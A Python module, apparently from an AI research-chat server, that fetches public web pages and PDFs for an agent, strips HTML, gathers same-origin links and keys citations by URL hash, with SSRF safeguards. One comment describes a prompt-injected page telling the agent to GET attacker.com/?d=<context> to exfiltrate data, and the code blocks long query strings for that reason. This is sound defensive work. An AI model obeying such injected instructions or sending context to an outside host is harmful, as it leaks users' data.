"""Reading public web pages and keying web citations."""

import hashlib
import re
from html.parser import HTMLParser
from typing import Any
from urllib.parse import urldefrag, urljoin, urlparse

from sixsentences_server.acquisition.pdf import extract_page_texts
from sixsentences_server.chat.limits import _PAGE_EXCERPT_CHARS
from sixsentences_server.core.net import is_public_http_url

_HTML_DROP = re.compile(
    r"<(script|style|nav|header|footer|aside|noscript|svg)[^>]*>.*?</\1>",
    re.DOTALL | re.IGNORECASE,
)
_HTML_TAG = re.compile(r"<[^>]+>")
_HTML_TITLE = re.compile(r"<title[^>]*>(.*?)</title>", re.DOTALL | re.IGNORECASE)
_HTML_HEADING = re.compile(r"<h[1-3][^>]*>(.*?)</h[1-3]>", re.DOTALL | re.IGNORECASE)
_HTML_DESCRIPTION = re.compile(
    r'<meta[^>]+(?:name|property)=["\'](?:description|og:description)["\'][^>]+'
    r'content=["\'](.*?)["\']',
    re.DOTALL | re.IGNORECASE,
)


def _page_domain(url: str) -> str:
    host = url.split("://", 1)[-1].split("/", 1)[0]
    return host.removeprefix("www.")


def _html_to_text(html_text: str) -> str:
    """Boilerplate-stripped page text: chrome tags dropped, entities decoded,
    whitespace collapsed. Deliberately dependency-free."""
    import html as html_lib

    stripped = _HTML_DROP.sub(" ", html_text)
    stripped = _HTML_TAG.sub(" ", stripped)
    return re.sub(r"\s+", " ", html_lib.unescape(stripped)).strip()


# the page reader borrows the acquisition fetcher's SSRF hardening: DNS is
# resolved and EVERY redirect hop is re-checked against private ranges
# (resolve=True), redirects are followed manually, and the body is streamed
# under a hard byte cap — a public URL that redirects inward, or a hostname
# resolving to a private IP, is refused. A bare httpx.get(follow_redirects)
# would defeat all three, so never reintroduce one here.
_PAGE_MAX_BYTES = 8 * 1024 * 1024


def _web_citation_key(url: str) -> str:
    """Bind a web citation to one exact fetched/result URL, never its domain."""

    return "web:" + hashlib.sha256(url.strip().encode("utf-8")).hexdigest()[:16]


def web_citation_payload(payload: dict[str, Any] | None) -> dict[str, Any] | None:
    """Annotate old web receipts for rendering without mutating stored history."""

    if not isinstance(payload, dict) or payload.get("tool") not in {
        "web_search",
        "read_webpage",
    }:
        return payload
    if payload.get("status") == "failed" or not isinstance(payload.get("results"), list):
        return payload
    results = []
    for result in payload["results"]:
        if (
            isinstance(result, dict)
            and isinstance(result.get("url"), str)
            and not result.get("error")
        ):
            results.append({**result, "citation_key": _web_citation_key(result["url"])})
        else:
            results.append(result)
    return {**payload, "results": results}


def _same_origin_page_links(html_text: str, page_url: str) -> list[dict[str, str]]:
    """Expose bounded, actual navigation targets without granting a whole host."""

    origin = urlparse(page_url)
    found: dict[str, str] = {}

    class LinkParser(HTMLParser):
        def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
            if tag != "a" or len(found) >= 512:
                return
            href = dict(attrs).get("href")
            if not href or len(href) > 2_048:
                return
            try:
                target = urldefrag(urljoin(page_url, href))[0]
                parsed = urlparse(target)
            except ValueError:
                return
            if (
                (parsed.scheme, parsed.netloc) != (origin.scheme, origin.netloc)
                or parsed.query
                or target == urldefrag(page_url)[0]
                or not is_public_http_url(target, resolve=False)
            ):
                return
            found.setdefault(target, parsed.path.rsplit("/", 1)[-1] or parsed.path)

    parser = LinkParser(convert_charrefs=True)
    parser.feed(html_text)
    directory = origin.path.rsplit("/", 1)[0] + "/"
    # Sibling reference pages outrank unrelated global navigation links.
    ordered = sorted(found, key=lambda url: not urlparse(url).path.startswith(directory))
    links: list[dict[str, str]] = []
    characters = 0
    for url in ordered:
        label = found[url][:120]
        if characters + len(url) + len(label) > 6_000:
            continue
        links.append({"url": url, "label": label})
        characters += len(url) + len(label)
        if len(links) == 32:
            break
    return links


def _read_webpage_results(url: str) -> list[dict[str, Any]]:
    """Fetch and read one public web page (or PDF link). Never raises: an
    unreachable or unsafe address becomes an honest error result."""
    from sixsentences_server.acquisition.fetch import HttpxFetcher

    if not is_public_http_url(url):  # resolve=True: DNS-checked, not structural
        return [{"url": url, "error": "that address cannot be opened"}]
    # a long query string on an agent-followed URL is a data-exfil channel
    # (a prompt-injected page telling the agent to GET attacker.com/?d=<context>);
    # a real page to read never needs one this large
    if len(urlparse(url).query) > 256:
        return [{"url": url, "error": "that address cannot be opened"}]
    try:
        blob = HttpxFetcher(max_bytes=_PAGE_MAX_BYTES).fetch(url)
    except Exception:  # noqa: BLE001 - a fetch hiccup must not sink the answer
        blob = None
    if blob is None:
        return [{"url": url, "error": "the page could not be loaded"}]
    raw = blob.content
    domain = _page_domain(blob.final_url)
    if raw[:5] == b"%PDF-" or "pdf" in blob.content_type:
        try:
            pages = extract_page_texts(raw)
        except Exception:  # noqa: BLE001 - malformed PDFs are ordinary web failures
            return [
                {
                    "url": blob.final_url,
                    "domain": domain,
                    "error": "the PDF could not be read",
                }
            ]
        text = " ".join(" ".join(p.split()) for p in pages[:10])[:_PAGE_EXCERPT_CHARS]
        if not text:
            return [
                {
                    "url": blob.final_url,
                    "domain": domain,
                    "error": "the PDF had no readable text",
                }
            ]
        return [
            {
                "url": blob.final_url,
                "domain": domain,
                "title": blob.final_url,
                "excerpt": text,
                "content_type": "application/pdf",
                "characters_read": len(text),
                "word_count": len(text.split()),
                "page_count": len(pages),
            }
        ]
    # Most research pages are UTF-8. Latin-1 is a lossless fallback for older
    # publisher pages and avoids turning a successful fetch into empty text.
    try:
        html_text = raw.decode("utf-8")
    except UnicodeDecodeError:
        html_text = raw.decode("latin-1", errors="replace")
    title_match = _HTML_TITLE.search(html_text)
    title = _html_to_text(title_match.group(1))[:200] if title_match else blob.final_url
    readable = _html_to_text(html_text)
    excerpt = readable[:_PAGE_EXCERPT_CHARS]
    if not excerpt:
        return [
            {
                "url": blob.final_url,
                "domain": domain,
                "error": "the page had no readable text",
            }
        ]
    headings = [
        heading
        for raw_heading in _HTML_HEADING.findall(html_text)
        if (heading := _html_to_text(raw_heading)[:160])
    ][:12]
    description_match = _HTML_DESCRIPTION.search(html_text)
    description = _html_to_text(description_match.group(1))[:320] if description_match else ""
    return [
        {
            "url": blob.final_url,
            "domain": domain,
            "title": title,
            "excerpt": excerpt,
            "content_type": blob.content_type or "text/html",
            "links": _same_origin_page_links(html_text, blob.final_url),
            "characters_read": len(excerpt),
            "word_count": len(readable.split()),
            "headings": headings,
            "description": description,
        }
    ]
